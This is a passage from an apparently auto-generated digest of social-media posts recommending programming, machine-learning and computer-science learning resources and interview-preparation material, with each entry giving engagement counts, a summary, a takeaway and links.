  - **Takeaway:** Debatable but genuinely useful implement-it-yourself syllabus; replies expose how ambitious it really is.
  - 🏷 data structures, cs curriculum, c++, haskell, learning checklist
- **[Free backend playlist: HTTP to routing, security, scaling](https://x.com/therajshivam/status/1956185918605582373)** ⭐  
  `shivam ✶` · `2025-08-15` · `27 replies · 3.7K likes · 228.3K views`
  - **Essence:** OP shares a YouTube playlist on backend engineering that starts from HTTP and walks through routing, security and scaling, calling it simple, clear and actually useful and crediting @sriniously; his thread just repeats the link and says he's glad it helps. Replies call it a goldmine and an underrated gem, with several saying they're starting their backend journey with it and one joking they started a company after watching it.
  - **Takeaway:** Heavily bookmarked (7.1K) free backend curriculum - a reliable starting roadmap for self-taught devs.
  - 🏷 backend, playlist, http, learning resources
- **[Most underrated playlist to learn backend from first principles](https://x.com/code_kartik/status/1966078512651284855)** ⭐  
  `Kartik` · `2025-09-11` · `48 replies · 6K likes · 273.5K views`
  - **Essence:** OP calls an image-linked playlist one of the most underrated resources for learning backend from first principles, saying people keep posting it yet nobody consumes the goldmine. Only two conversation tweets were captured, so no reply discussion is available.
  - **Takeaway:** Second high-bookmarked (8,980) backend playlist rec in a row - the actual link lives in the attached screenshot.
  - 🏷 backend, first principles, playlist, learning resources
- **[4000-word roadmap to master ML math before 2026](https://x.com/Hesamation/status/1964070412163203499)** ⭐  
  `ℏεsam` · `2025-09-05` · `7 replies · 887 likes · 41.8K views`
  - **Essence:** OP says now is the best time to get cracked at the mathematics behind machine learning and that he's found the perfect roadmap: a 4,000-word blog on what to learn (no fluff) and how to learn it. His follow-up says 'check it out here, and start now'. No reply discussion was captured beyond two conversation tweets.
  - **Takeaway:** A specific ML-math study roadmap for people who keep deferring the fundamentals.
  - 🏷 ml math, roadmap, calculus, self study
- **[Stop taking ML courses - just train a model](https://x.com/vikhyatk/status/1931196085508481370)** ⭐  
  `vik` · `2025-06-07` · `53 replies · 2.8K likes · 207.5K views`
  - **Essence:** OP begs newcomers to ML to stop enrolling in yet another 'mathematics foundation III' online course and instead train something - finetune ResNet-50, do a Stable Diffusion LoRA, anything but another course. His self-thread concedes courses have value only when paired with real practice and that many confuse taking courses with learning, jokes a react-to-a-video course was more entertaining than Game of Thrones, and shares that his first attempt was a YouTube-to-MIDI piano model that kept pressing random keys. Replies agree they learned far more in practice than from the Coursera/Octave era, and one says just train bad, decent and good models.
  - **Takeaway:** Popular build-first pushback against course-hoarding - useful counterweight to roadmap threads.
  - 🏷 machine learning, learning by doing, finetuning, courses
- **[2 playlists to understand any ML paper](https://x.com/victor_explore/status/1891722048902201472)** ⭐  
  `Victor` · `2025-02-18` · `5 replies · 884 likes · 73.4K views`
  - **Essence:** OP claims that studying two playlists - machine learning and deep learning - is enough to pick up any ML paper and understand it, promising a roadmap post soon and dropping both YouTube links in the follow-up. Replies thank him and one asks for prerequisites beyond basic-to-intermediate maths (having already covered the GATE DA syllabus).
  - **Takeaway:** Tightly scoped, heavily saved (1,404 bookmarks) video curriculum aimed at reading papers.
  - 🏷 machine learning, deep learning, playlist, papers
- **[Free course for people who already code](https://x.com/victor_explore/status/1889718935181992220)** ⭐  
  `Victor` · `2025-02-12` · `7 replies · 2.1K likes · 159.2K views`
  - **Essence:** OP recommends a free course designed for people with some coding experience and, in the follow-up, drops course.fast.ai plus a link to a related post of his. Replies mostly thank him; one asks where to find the course and others say they'll check it out.
  - **Takeaway:** fast.ai is still the standard practical deep-learning entry point - 2,803 bookmarks prove demand.
  - **Try it:** [course.fast.ai](https://course.fast.ai)
  - 🏷 deep learning, fast.ai, free course, practical ml
- **[Gen AI roadmap: Karpathy, transformers, fine-tuning, RAG, agents](https://x.com/romitheguru/status/1889866779138109847)**  
  `Romee Panchal` · `2025-02-13` · `6 replies · 678 likes · 33K views`
  - **Essence:** OP's path for people who already know Python and neural-net basics: go through Karpathy's Zero to Hero series, train a small transformer on a toy dataset with Hugging Face to understand training/tokenization/inference, then fine-tune a pretrained LLM, then move to RAG and agentic systems, using ChatGPT or Claude for project ideas. His self-thread stresses practical skills that solve company problems, notes AI engineers are not data scientists, links DataCamp's fine-tuning tutorial and an LLM handbook, and frames building projects to expose your gaps as the real test. Replies split into two tracks - pure LLM/agent work versus MLE/data-science fundamentals that actually get you hired - and …
  - **Takeaway:** Actionable staged GenAI roadmap, with replies clarifying the AI-engineer vs MLE fork.
  - 🏷 genai, roadmap, rag, fine-tuning, karpathy
- **[NVIDIA made all its courses free](https://x.com/konradgajdus/status/1884352358253039906)** ⭐  
  `konrad` · `2025-01-28` · `275 replies · 54.4K likes · 4M views`
  - **Essence:** OP announces that NVIDIA made all of its courses free, and his follow-ups share a new link after the original broke, note there is some CUDA content but it is otherwise 'pretty generic', and report 'you guys broke the site'. Replies ask whether the courses lock you into NVIDIA systems or libraries, one says the content was always free for them, and another reacts with a flat 'uhh'.
  - **Takeaway:** High-reach alert (3.9M views, 38,935 bookmarks) on free NVIDIA training including CUDA material.
  - 🏷 nvidia, free courses, cuda, upskilling
- **[Two approaches to mastering ML and getting hired](https://x.com/kmeanskaran/status/1882873136892555553)** ⭐  
  `Karan🧋` · `2025-01-24` · `24 replies · 1.5K likes · 72.8K views`
  - **Essence:** OP frames mastering ML as two approaches: (1) maths, in-depth neural networks and transformer/stable-diffusion architectures, and (2) fine-tuning, API gateways, agents and ML system design. His self-thread advises keeping them separate with different time budgets - 1 hour/day on skill 1, 4 hours/day on skill 2 - prioritising skill 2 for the resume because skill 1 is the long game ('just skill 2 makes you an Uber driver, skill 1 too makes you an F1 driver'), while insisting it's '1 and 2 both', MLOps is critical, statistics matter for feature engineering, and he spends weekends on path 1 plus side projects with agentic frameworks. Replies add a third track (MLOps: deploy, scale, monitor) …
  - **Takeaway:** Clear theory-vs-applied learning framework; the consensus that you need both tracks is the takeaway.
  - 🏷 ml career, learning tracks, mlops, system design
- **[Week-by-week path from logistic regression to transformers](https://x.com/romitheguru/status/1882655346319376664)**  
  `Romee Panchal` · `2025-01-24` · `7 replies · 257 likes · 14.2K views`
  - **Essence:** OP promotes a structured, week-by-week learning path with resources, projects and practical tips to get from logistic regression to transformers, sharing a Substack link and advising to learn basic operations first and pick up the rest along the way. Replies ask whether to learn PyTorch first and praise the references and structure.
  - **Takeaway:** Dated but concrete weekly ML roadmap; still a decent checklist of intermediate topics.
  - 🏷 ml roadmap, transformers, substack, structured learning
- **[16-year-old's 5-hour neural net math guide, then he vanished](https://x.com/hamptonism/status/1882296260805447811)** ⭐  
  `ₕₐₘₚₜₒₙ` · `2025-01-23` · `57 replies · 12.3K likes · 779.5K views`
  - **Essence:** OP marvels that a 16-year-old created a 5-hour complete guide to the mathematics of neural networks and backpropagation and then completely disappeared. Replies joke he must be at a US government black site or got grounded, others say he is clearly planning a reinforcement-learning follow-up, that you can just find him on Twitter, and one points to his own reply saying he went back to school; a couple post flame replies.
  - **Takeaway:** Pointer to a beloved 5-hour backprop maths resource - and where its teen author went.
  - 🏷 neural networks, backpropagation, video course, math
- **[How McIlroy fit a 250kB dictionary into 64kB of RAM](https://x.com/abhi9u/status/1880527449471217844)** ⭐  
  `Abhinav Upadhyay` · `2025-01-18` · `44 replies · 3.6K likes · 355.6K views`
  - **Essence:** OP tells the story of Douglas McIlroy's 1970s Unix spell-checker: fitting a 250kB dictionary into 64kB with fast lookups when even gzip -9 only reaches 85kB - instead of generic compression, McIlroy analysed the data distribution and built an algorithm just 0.03 bits from the theoretical limit, still unbeaten, framed as a lesson in designing to constraints. The self-thread links his article and clarifies that the successive hash differences (not the codes) were geometrically distributed; replies call it a sign that constraints bred creativity, nitpick where the theoretical limit of 13.57 bits/word comes from, and link a similar Wordle word-list compression golf challenge.
  - **Takeaway:** Great engineering short-story with article link; the clarification replies make it rigorous.
  - **Try it:** [http://golf.horse/wordle](http://golf.horse/wordle/)
  - 🏷 compression, unix history, algorithms, systems design
- **[11 best foreign college lectures for CS](https://x.com/cneuralnetwork/status/1868649779263426672)** ⭐  
  `neural nets.` · `2024-12-16` · `40 replies · 3.8K likes · 296.5K views`
  - **Essence:** OP lists 11 of the best foreign college lectures for CS: Oppenheim on signals, MIT 6.006 intro to algorithms, Jack Buffington on digital logic, MIT 6.042J maths for CS, CMU computer architecture (Spring 2015), MIT 18.404 theory of computation, Berkeley CS162 OS, CMU 15-445 databases, a CSU Sacramento compilers course, CMU CS340 computer networks, and Stanford CS229 machine learning. Replies include Perplexity's Aravind Srinivas saying these are 'more essential than ever before', praise for the legendary CMU database course, a claim the 2010 MIT discrete-math version is better, an IIT Delhi alternative for OS and compilers, and jokes that the list will be copied to LinkedIn.
  - **Takeaway:** Excellent free-curriculum map across core CS (7,291 bookmarks) with version debates in replies.
  - 🏷 lectures, mit, cmu, curriculum, free education
- **[The ~100-page paper colleges should teach in computer architecture](https://x.com/drummatick/status/1811047366331646123)** ⭐  
  `Saurabh Kumar` · `2024-07-10` · `24 replies · 4.3K likes · 444.3K views`
  - **Essence:** OP wishes colleges taught this roughly 100-page paper in computer architecture, praising how much it covers about cache, OS, threads, the memory controller and how the CPU juggles between them, and recommends it to 2nd- and 3rd-year students as a one-or-two-day read; he links the PDF and admits he wouldn't have taken the course without his degree. Replies debate whether any of it is outdated, point to Computer Systems: A Programmer's Perspective as what colleges do teach, note UCSD covers it while many Cal State programs don't, argue software engineers should know the hardware, question '113 pages in a day or two', and one says it helped him clear an ARM interview.
  - **Takeaway:** Highly saved (7,983 bookmarks) systems-fundamentals reading rec with the PDF linked in the thread.
  - 🏷 computer architecture, memory, cpu, systems programming, paper
- **[The fastest path to actually getting competent at ML](https://x.com/arithmoquine/status/1799825345199415397)** ⭐  
  `henry` · `2024-06-09` · `37 replies · 2.5K likes · 325.2K views`
  - **Essence:** OP shares the fastest path to getting competent at ML - roughly what he did himself with the noise and sidequests removed (the roadmap is in an attached image). The self-thread stresses that the sidequests do the heavy lifting: applying the stuff to real projects, like spending weeks trying to classify brain signals in real time, and warns that tutorials alone leave you able to do ML without understanding ML. Replies range from 'can confirm this works to be somewhat ok at pretending' to someone saying it is the first how-to-learn guide that sounds like the right way, plus jokes about being dumb and a claim that linear algebra is the weirdest gatekeeping ploy.
  - **Takeaway:** Anti-roadmap roadmap: the sequencing plus the 'projects do the heavy lifting' caveat.
  - 🏷 ml learning, roadmap, projects, self study
- **[12-hour practical NLP course released free on YouTube](https://x.com/ramsri_goutham/status/1791332967786143802)**  
  `Ramsri Goutham Golla` · `2024-05-17` · `14 replies · 333 likes · 28.3K views`
  - **Essence:** OP releases his 12+ hour course 'Practical Introduction to Natural Language Processing' free on YouTube as the fundamentals path into the LLM, RAG and AI-agent era, covering dataset creation, text-to-vector methods (TF-IDF, Word2Vec, sentence transformers), visualisation, LLM APIs like OpenAI, deploying NLP APIs and LLM SaaS basics. The self-thread links the playlist, notes prior buyers of his learnnlp.academy platform get a new LLM module, and he advises building on Next.js in 2024 with Copilot and Cursor doing the heavy lifting rather than Bubble. Replies call it a goldmine and debate whether Bubble is still worth recommending.
  - **Takeaway:** Free full NLP curriculum - useful onboarding for LLM-era fundamentals.
  - 🏷 nlp, course, word2vec, llm fundamentals, free education
- **[The colleague-approved Rust starter stack](https://x.com/codingmickey/status/1791173266087760246)**  
  `Kartik Jolapara` · `2024-05-16` · `8 replies · 262 likes · 25.4K views`
  - **Essence:** OP shares what a colleague told him at the start of his internship when he asked how to learn Rust: The Rust Book, Jon Gjengset's channel, Rust for Rustaceans, This Week in Rust, and the rust tag on Lobsters - noting it would work for anyone learning any new language because it is less about the language and more about the mindset (the point is in the second-to-last paragraph). Replies add Zero to Production as a great book, praise Jon's channel as a goldmine after basic projects, debate Rust vs Go, and suggest Discord and the official book.
  - **Takeaway:** Tight, credible Rust starter kit spanning book, video, newsletter and community.
  - **Try it:** [doc.rust-lang.org/book](https://doc.rust-lang.org/book/) · [rust-for-rustaceans.com](https://rust-for-rustaceans.com) · [this-week-in-rust.org](https://this-week-in-rust.org) · [lobste.rs/t/rust](https://lobste.rs/t/rust)
  - 🏷 rust, programming languages, learning resources, books
- **[Core CS book picks: OSTEP, Patterson, Dragon Book, Knuth](https://x.com/Kartikayb77/status/1789371027803590958)**  
  `Kartikay` · `2024-05-11` · `3 replies · 42 likes · 2.5K views`
  - **Essence:** In a thread opened with the observation that reading a great CS book makes every blog you read before it feel shallow, OP recommends starting points: Operating System: Three Easy Pieces for OS, Patterson for architecture, the Dragon Book for compilers, Forouzan for networks, and anything by Knuth ('GOAT'), adding he is more of a systems person and others can add more. Replies ask for Amazon links and cheaper substitutes for the costly first book, and one shares an Amazon link.
  - **Takeaway:** Compact classic-book shopping list for the core CS subjects.
  - **Try it:** [amzn.to/4ajBm4r](https://amzn.to/4ajBm4r)
  - 🏷 computer science books, ostep, compilers, knuth, reading list
- **[teachyourselfcs.com - the textbook-based CS curriculum](https://x.com/theanuragdev/status/1787159383132242317)**  
  `Anurag` · `2024-05-05` · `2 replies · 28 likes · 3.3K views`
  - **Essence:** OP shares teachyourselfcs.com (recommended to him by @RajGM_Hacks) as a quote-tweet of a thread arguing 'you're only about twenty textbooks behind the most cracked person you know' and someone wishing for a site that just lists the 20 textbooks that put you ahead of 99% of people in a field. Replies say it matches their engineering syllabus exactly and thank him for the find.
  - **Takeaway:** The site-level answer to 'which 20 textbooks?' - a curated CS curriculum worth opening.
  - **Try it:** [teachyourselfcs.com](https://teachyourselfcs.com)
  - 🏷 curriculum, textbooks, computer science, self study
- **[Curated list of systems, DB and distributed-systems blogs](https://x.com/eatonphil/status/1727451113509814536)** ⭐  
  `Phil Eaton` · `2023-11-22` · `6 replies · 1.1K likes · 195.7K views`
  - **Essence:** OP shares his personal list of blogs to follow for the holiday weekend at lists.eatonphil.com/blogs.html, starting with systems programming and systems, then following up with compilers and interpreters, databases and distributed systems, noting it is not complete and he updates it as he remembers more frequent bloggers. Replies thank him, one says it is a great way to spend a Saturday morning, and another spots Eli's blog near the top.
  - **Takeaway:** High-signal reading list (2,394 bookmarks) for systems-minded engineers.
  - **Try it:** [lists.eatonphil.com/blogs.html](https://lists.eatonphil.com/blogs.html)
  - 🏷 blogs, systems programming, databases, distributed systems, reading list
- **[Top 5 Solidity tutorials for a first smart contract in 2 hours](https://x.com/Param_eth/status/1509082394053120001)**  
  `Param` · `2022-03-30` · `17 replies · 447 likes`
  - **Essence:** OP ranks five YouTube courses for writing your first Solidity smart contract in under two hours: PatrickAlphaC's Solidity/blockchain/smart-contract course (2,047,444 views), DappUniversity's MASTER Solidity step-by-step (102,648 views), DappUniversity's full Ethereum/EVM course (619,846 views), Simplilearn's Solidity for beginners (58,000 views) and Edureka's smart-contract programming tutorial (25,876 views). Replies are almost entirely save-bot tags, thread-unroll requests and thanks.
  - **Takeaway:** Curated Solidity starting points with view counts as a popularity signal.
  - 🏷 solidity, web3, smart contracts, course, ethereum
- **[React roadmap in 8 grouped steps](https://x.com/0xBoneyBoi/status/1508146225865928706)**  
  `boney` · `2022-03-27` · `36 replies · 707 likes`
  - **Essence:** OP posts a React learning roadmap split into eight groups: Create React App, JSX and conditional rendering; functional components, lifecycle, useState and useEffect; useRef, contexts, useContext and useCallback; prop passing, higher-order components and React Router; Next.js SSR/SSG with Axios API calls; state management first with Context, then Redux; and React portals, Suspense and testing with Jest - closing with 'machines predict humans better than humans can predict themselves'. Replies thank him, joke that the algorithm already knows what they need, and save it for later.
  - **Takeaway:** Clean, ordered React curriculum - the hook-by-hook grouping is the useful part.
  - 🏷 react, roadmap, frontend, next.js, redux
- **[Free resources to learn Web3 development](https://x.com/Param_eth/status/1508110815609909255)**  
  `Param` · `2022-03-27` · `23 replies · 835 likes`
  - **Essence:** OP's free Web3 stack: CryptoZombies (interactive school where you learn Solidity by building your own crypto-collectible game), official Solidity docs for Remix, Awesome Solidity, Nader Dabit's full-stack web3 development guide, LearnWeb3DAO (build projects, team up globally, hackathons and prizes), Ethernaut (CTF game where each level is a contract you must hack), useWeb3 (tutorials, challenges, courses, boilerplates) and the Smart Contract Programmer channel. No reply digest was captured beyond 11 conversation tweets.
  - **Takeaway:** Solid free on-ramp to smart-contract development, with hands-on CTF practice included.
  - **Try it:** [http://cryptozombies.io](http://cryptozombies.io) · [http://learnweb3.io](http://learnweb3.io) · [ethernaut.openzeppelin.com](https://ethernaut.openzeppelin.com) · [http://useweb3.xyz](http://useweb3.xyz)
  - 🏷 web3, solidity, free resources, smart contracts, learning
- **[Learn Solidity in 30 days: day-by-day roadmap](https://x.com/Param_eth/status/1507754985928691714)**  
  `Param` · `2022-03-26` · `30 replies · 999 likes`
  - **Essence:** OP's 30-day Solidity roadmap: days 1-3 cover the basics - introduction, understanding Ethereum, Solidity features, environment setup, Remix IDE and basic syntax; days 4-7 datatypes, variables and operators including globals, comments and a hello-world contract; days 8-11 conditionals, loops, comparisons and strings; days 12-15 data storage - arrays, mappings, structs and enums - with the rest of the month continuing in the thread. No reply digest was captured despite 30 replies.
  - **Takeaway:** Concrete day-blocked plan for Solidity beginners - pairs with his resource list.
  - 🏷 solidity, 30 day roadmap, web3, smart contracts
- **[Build your own text editor, OS, database or VM](https://x.com/TrisH0x2A/status/2010454753114009624)** ⭐  
  `trish` · `2026-01-11` · `18 replies · 1.6K likes · 67.2K views`
  - **Essence:** OP's 'bored? try these' list of four from-scratch builds: a text editor (the kilo tutorial), your own operating system, your own database (cstack's SQLite-style tutorial) and your own virtual machine (LC-3). Replies say the second link helped a lot, note one link is dead, add 'build your own vector store from scratch' as a fifth, request a build-your-own vulnerability scanner, thank him, and ask how he finds all these resources.
  - **Takeaway:** Four canonical from-scratch tutorials - dependable learning starters with a dead-link caveat.
  - **Try it:** [http://viewsourcecode.org/snaptoken/kilo](http://viewsourcecode.org/snaptoken/kilo/) · [http://cstack.github.io/db_tutorial](http://cstack.github.io/db_tutorial/) · [http://jmeiners.com/lc3-vm](http://jmeiners.com/lc3-vm/)
  - 🏷 build from scratch, text editor, database, operating system, virtual machine
- **[8 Python projects instead of tutorials](https://x.com/vivoplt/status/2008418399395999834)** ⭐  
  `Vivo` · `2026-01-06` · `43 replies · 5K likes · 223.9K views`
  - **Essence:** OP's argument: do not overcomplicate learning Python - build a password manager (file handling, hashing), a URL shortener (routing, IDs, persistence), a todo app with deadlines (CRUD and state), a web scraper (requests, parsing, rate limits), a CLI expense tracker (logic, files, edge cases), a log analyzer (files, timestamps, patterns), a simple recommender using similarity rules rather than ML magic, and an email automation script (SMTP, scheduling) - concluding 'the best way to learn Python? Projects. Not tutorials.' Replies agree you only learn by building and that tutorials create the illusion of learning; the author replies with quick affirmations.
  - **Takeaway:** Project ladder mapping each build to the concept it teaches - one of the most-saved (6,012) learning threads.
  - 🏷 python, projects, learning by doing, cli tools, tutorial fatigue
- **[Build-your-own-Git playlist for low-level fundamentals](https://x.com/Abhishekcur/status/1862899412907032583)** ⭐  
  `Abhishek🌱` · `2024-11-30` · `10 replies · 2.6K likes · 263.9K views`
  - **Essence:** OP recommends a really comprehensive playlist for building Git from scratch to understand how Git really works behind the scenes and build a solid low-level systems foundation - advising not to watch it all, just learn the concepts you need as you need them. The self-thread corrects course: the playlist is in Rust, not C, but nothing else is as comprehensive; he also links Write Yourself a Git (wyag.thb.lt) as a deeper companion read, notes the playlist is a solo creator's work in partnership with CodeCrafters and is 100% free on YouTube, and says he will build real projects next. Replies ask whether it is proprietary CodeCrafters content and why he shares without watching.
  - **Takeaway:** Two strong Git-under-the-hood resources plus honest clarification of what the playlist actually is.
  - **Try it:** [wyag.thb.lt](https://wyag.thb.lt)
  - 🏷 git, systems programming, rust, version control, build from scratch
- **[Sys0 launches an interactive systems course and gets accused of repackaging open source](https://x.com/codersGyan/status/2111029871925194892)**  
  `Rakesh K` · `2026-10-16` · `40 replies · 28 reposts · 307 likes · 325 bookmarks · 37.8K …`
  - **Essence:** Rakesh K launched sys0.in, an interactive way to learn systems programming, and the reply section turned into a plagiarism trial. Multiple replies accuse him of taking the open-source breakscale.tech, adding a paywall and charging around ₹4,000; one calls it '1:1 cloning' and another says big creators are copying college students' open-source work. Rakesh denies it and tells critics to try the free lessons and lab before concluding, while defenders say the step-by-step labs are original and the free tier is real. The launch itself is thin - a link and 'try interacting with it' - so the durable signal is the accusation pattern, not the product detail.
  - **Takeaway:** A launch buried by a copying scandal: useful as a reminder to document provenance and licensing before monetizing an educational product, whatever the truth here.
  - **Try it:** [sys0.in](https://sys0.in/) · [breakscale.tech](https://breakscale.tech/)
  - 🏷 systems-programming, education, plagiarism, open-source, launch
- **[systemdesign.io link, plus a DP path: CSES, AtCoder, LeetCode hard, Codeforces](https://x.com/divyansh_1729/status/2114400113515012360)**  
  `divyansh` · `2026-10-25` · `119 replies · 1.4K reposts · 15.6K likes · 51.1K bookmarks …`
  - **Essence:** divyansh posts only the link systemdesign.io with 'nerds, thank me later'. The post got 15.6K likes, 51K bookmarks and 2.5M views. The useful part is a self-reply on learning DP from first principles: start with CSES dynamic programming and the AtCoder DP contest, then move to LeetCode hard DP and non-standard Codeforces DP problems, so you learn to think and not to memorize patterns. Other thread posts are promotion. Replies add the Backend from First Principles site (a 27-chapter reference at backend-from-first-principle.vercel.app) and selftrackr.vercel.app. One reply says nothing is built yet, so the link alone proves little.
  - **Takeaway:** Save the DP path. The systemdesign.io link has no description, so check what it offers before you rely on it.
  - **Try it:** [systemdesign.io](https://systemdesign.io/) · [backend-from-first-principle.vercel.app](https://backend-from-first-principle.vercel.app/)
  - 🏷 system-design, dp, cses, atcoder, learning-path
- **[Discovering Each Other Without Addresses | The Zeroconf Stack](https://www.reddit.com/r/Btechtards/comments/1uamn7x/discovering_each_other_without_addresses_the/)**  
  `u/East-Muffin-6472` · `2026-06-20` · `↑9 · 5 comments`
  - **Essence:** OP explains how wanting four Raspberry Pis to auto-appear on his Mac led him down the Zeroconf rabbit hole — mDNS, DNS-SD and WiFi-Direct — written as a student-teacher dialogue and tied to his use of the grove library in the smoltorrent project, covering how AirDrop works with no router via AWDL time-slicing. The small reply section is dominated by a sharp question: 'Is this AI generated?' OP admits the post is a reformed conversation with Claude that he turned into a blog, and defends the piece otherwise. Tone is friendly, with a couple of quick thanks.
  - **Takeaway:** A compact mental model of how devices find each other without a DNS server, and an honest example of turning an AI tutoring chat into a publishable technical blog.
  - **Try it:** [github.com/swarnim-j/grove](https://github.com/swarnim-j/grove) · [github.com/YuvrajSingh-mist/smoltorrent](https://github.com/YuvrajSingh-mist/smoltorrent)
  - 🏷 zeroconf, mdns, networking, raspberry-pi, technical-writing
- **[145 programming challenges/projects you can build this summer! (thanks 4chan)](https://www.reddit.com/r/Btechtards/comments/1u80z0r/145_programming_challengesprojects_you_can_build/)** ⭐  
  `u/Shonku_` · `2026-06-17` · `↑225 · 38 comments`
  - **Essence:** OP curates a 4chan /g/ list of 145 project/challenge ideas to build over summer, adds the Programming Contest Training Manual for the algorithmic side, and notes he's personally built about 25% of them — offering a reward to anyone who builds challenge #125 (or #87) with a technical blog documenting their mistakes. Replies praise the quality of /g/ discussions, several people immediately claim ideas (one has been 'planning 94 for ages', another realizes their first project was #4), and there are jokes about just asking Claude to build all 145 — to which OP replies he tried Claude Code and GPT with Codex and most fumbled on #87. The thread reads as a gold-mine share with high saves.
  - **Takeaway:** A ready-made backlog of 145 buildable projects plus a classic contest book — with an honest data point that current coding agents still fumble the harder systems challenges.
  - **Try it:** [drive.google.com/file/d/0B1pmQcNbCHKXN2NmZDRhOGUtZGY …](https://drive.google.com/file/d/0B1pmQcNbCHKXN2NmZDRhOGUtZGY1My00ZWFiLTg3MmEtNTk5MjJmYzE1MWZi/view?resourcekey=0-HHz2nYWtaOpmVArckbLC5w)
  - 🏷 project-ideas, dsa, learning-roadmap, coding-challenges, open-source-books
- **[I bought this because I saw it in my feed. Please stop posting books.](https://www.linkedin.com/feed/update/urn:li:activity:7474609670729478144)**  
  `Gilbert M.` · `2026-06-22` · `♥130 · 20 comments · 1 repost`
  - **Essence:** Gilbert, a Systems Development Engineer at Google, jokes that a book he kept seeing in his feed finally cost him money — and he's enjoying it — while asking people to stop posting books because he keeps buying them. The replies turn into a support group for the same 'illness': Dmitry Vostokov says he had the first edition long ago and bought the second on Kindle, another commenter ordered one two days earlier after seeing it three times, and there's a request for a blog-style book summary that Gilbert declines for lack of writing time. He also shows off two new calculators, the DM16C and R47, extending the books-and-calculators thread. The specific book title isn't in the text — it's in the …
  - **Takeaway:** A reminder of how effectively LinkedIn book posts convert to purchases, and a cue that the pictured book (title only in the image) is worth identifying.
  - 🏷 books, recommendation, reading, career-growth

</details>

<a id="interviews-oa-dsa"></a>

## Interviews, OA & DSA (32)

<details><summary><b>Show 32 entries</b> — Online assessments, interview experiences/questions, DSA prep, system design/HLD prep, contest problems</summary>

- **[5 multithreading design problems for Rubrik, Databricks and Google](https://x.com/86pushkar24/status/2036293854647951583)**  
  `Pushkar` · `2026-03-24` · `8 replies · 36 reposts · 337 likes · 15.6K views · 520 …`
  - **Essence:** Pushkar shares 5 concurrency design questions harvested from LeetCode Discuss via an n8n workflow: a job scheduler running tasks on threads, a race-condition-safe BookMyShow ticket booking system, the bathroom synchronisation problem (max 3, never a mixed group), a dependency executor you build from scratch with your own blocking queue, thread pool and executor (no java.util.concurrent), and a multithreaded web crawler - flagged as especially helpful for Rubrik, Databricks, Tower Ventures and Google. His thread asks for a solutions repo; replies say the BookMyShow one is super practical and the list is gold; 337 likes and 520 bookmarks.
  - **Takeaway:** A compact, interview-ready concurrency problem set targeting India's top-tier hiring companies.
  - 🏷 concurrency, multithreading, interview-prep, system-design
- **[LeetCode by pattern: 10 categories, ~40 problems for interviews](https://x.com/0xlelouch_/status/2036097093769818364)** ⭐  
  `Abhishek Singh` · `2026-03-23` · `20 replies · 296 reposts · 2.7K likes · 295.2K views · 5.8K …`
  - **Essence:** Abhishek's DSA prep list: sliding window (3, 76, 424, 904), two pointers, binary search, hashing + prefix sums, monotonic stack, heap/top-K, intervals, BFS/DFS, trees and DP basics - just 2-3 per pattern, write the template from memory, then speedrun variants. Replies say add tree and graph problems or you'll be underprepared, that people fail because they don't see patterns, that monotonic stack is less intuitive but often asked, and ask whether it's enough for medium or senior roles; 2,685 likes and 5,797 bookmarks on 295K views.
  - **Takeaway:** The classic pattern-based LeetCode sheet - extremely saved and quick to turn into a study plan.
  - 🏷 leetcode, dsa, interview-prep, patterns
- **[Retired interview question: distinct stream items in O(log log N) bits](https://x.com/finn_hulse/status/2032952738720477561)**  
  `Finn Hulse` · `2026-03-14` · `36 replies · 8 reposts · 451 likes · 97.8K views · 890 …`
  - **Essence:** Finn Hulse posts his retired favorite technical interview problem: given a stream of N not-necessarily-distinct integers from an O(N) universe, estimate how many distinct integers appear using only O(log(log N)) persistent storage, in 5 lines of pseudocode - and says there was a time he wouldn't work with someone who couldn't answer it. His thread hints that O(log log N) can't even encode N itself, that you use different hashes per iteration, and that hashing is goated. Replies propose the classic trailing-zeros-of-a-random-hash sketch (HyperLogLog territory), others call it esoteric trivia they'd refuse to answer, and one says it filters for memorizers rather than talent; 451 likes and 890 …
  - **Takeaway:** A polarizing interview question that doubles as a HyperLogLog explainer - and a debate on signal versus trivia.
  - 🏷 hyperloglog, interview-question, probabilistic-algorithms, streaming
- **[Blinkit off-campus SDE intern interview: design-led, real-time systems](https://x.com/AnushkaGup44956/status/2031435231396610266)**  
  `Anushka Gupta` · `2026-03-10` · `7 replies · 14 reposts · 217 likes · 14.3K views · 204 …`
  - **Essence:** Anushka shares a friend's off-campus Blinkit SDE intern experience: resume shortlisting, then a technical round built on project discussion and DSA that was highly design and reasoning oriented - why HTTP is insufficient for real-time apps and how WebSockets enable persistent full-duplex push, why MongoDB fits real-time systems (flexible schemas, high write throughput, horizontal scaling), trees/BSTs for leaderboards and order books, and designing a high-frequency order matching system with buy/sell books. Her follow-up tells the 153 bookmarkers to actually read it - they ask about whatever is on your resume, so know it plus fundamentals; replies are mostly 'I don't know this much' and …
  - **Takeaway:** A first-hand India off-campus interview transcript with the exact system-design themes Blinkit probes.
  - 🏷 interview-experience, blinkit, system-design, off-campus, real-time-systems
- **[Salesforce AMTS off-campus OA question (constraints up to 1e9)](https://x.com/HelloVyom/status/2022561385964884254)**  
  `Vyom` · `2026-02-14` · `27 replies · 12 reposts · 267 likes · 45.4K views · 244 …`
  - **Essence:** Vyom drops a Salesforce AMTS off-campus OA question. His thread commits to solving it and posts a solution later, noting the Salesforce OA had three questions of the same difficulty. Replies wrestle with the constraints - brute force looks easy until n hits 10^5, others see n = 10^9 and ask matrix exponentiation or simple DP, handle k > n with binary exp plus DP - and several admit they can't solve it; 267 likes and 244 bookmarks.
  - **Takeaway:** A real OA problem plus the constraint-reading discussion that decides the approach - useful for Salesforce prep.
  - 🏷 salesforce, oa, coding-problem, dp, interview-prep
- **[PrepArchive turns messy interview comment threads into structured logs](https://x.com/theEquinoxDev/status/2021620380189052928)**  
  `Aditya` · `2026-02-11` · `4 likes · 363 views · 2 bookmarks`
  - **Essence:** Aditya introduces PrepArchive, a searchable database that turns messy social-media comments asking about interviews into structured interview logs, with a waitlist at preparchive.in. No discussion is captured and engagement is minimal - 4 likes, 2 bookmarks on 363 views.
  - **Takeaway:** An attempt to productize crowdsourced interview experiences - watch whether the waitlist converts.
  - **Try it:** [preparchive.in](https://preparchive.in)
  - 🏷 interview-prep, startup, waitlist, database
- **['I conducted 50+ interviews at Google - here is how to pass'](https://x.com/abhishekcode42/status/2012545006423425088)** ⭐  
  `Abhishek` · `2026-01-17` · `2 replies · 42 reposts · 498 likes · 49.3K views · 989 …`
